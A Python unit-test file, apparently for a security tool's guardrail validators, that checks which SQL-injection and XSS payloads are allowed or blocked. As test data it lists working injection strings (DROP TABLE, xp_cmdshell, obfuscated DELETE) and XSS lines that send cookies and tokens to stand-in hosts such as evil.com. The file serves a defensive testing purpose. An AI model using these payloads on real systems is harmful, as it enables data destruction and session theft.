"""Pruebas unitarias para app/verifiers/guardrails.py."""

import pytest

from app.verifiers import (
    GuardrailViolationError,
    validate_sqli_payload,
    validate_xss_payload,
)

pytestmark = pytest.mark.unit


def test_validate_sqli_payload_allows_non_destructive_probes() -> None:
    """Permite sondas de lectura, booleanos y retardos temporales controlados."""
    safe_samples = [
        "laptop' AND '1'='1",
        "1 AND 1=1",
        "test' AND (SELECT CASE WHEN (1=1) THEN pg_sleep(4) ELSE pg_sleep(0) END) IS NULL -- ",
    ]
    for sample in safe_samples:
        assert validate_sqli_payload(sample) == sample


@pytest.mark.parametrize(
    "forbidden",
    [
        "'; DROP TABLE users; --",
        "1; DELETE FROM orders WHERE 1=1",
        "admin' OR 1=1; DR/**/OP TABLE accounts;--",
        "%44%45%4C%45%54%45 FROM users",
        "1; UPDATE users SET role='admin'",
        "'; EXEC xp_cmdshell('whoami');--",
    ],
)
def test_validate_sqli_payload_blocks_destructive_or_obfuscated_queries(forbidden: str) -> None:
    """Bloquea instrucciones destructivas incluso ofuscadas con comentarios o URL encoding."""
    with pytest.raises(GuardrailViolationError):
        validate_sqli_payload(forbidden)


def test_validate_xss_payload_allows_benign_triggers_and_blocks_exfiltration() -> None:
    """Permite marcadores locales benignos y rechaza exfiltración o carga externa."""
    safe = "<img src=x onerror=\"alert('secagnt1234')\">"
    assert validate_xss_payload(safe) == safe

    for dangerous in [
        "<script>fetch('https://evil.com?c=' + document.cookie)</script>",
        "<img src=x onerror=navigator.sendBeacon('https://attacker.local',localStorage.token)>",
        "<script src='https://evil.com/hook.js'></script>",
    ]:
        with pytest.raises(GuardrailViolationError):
            validate_xss_payload(dangerous)
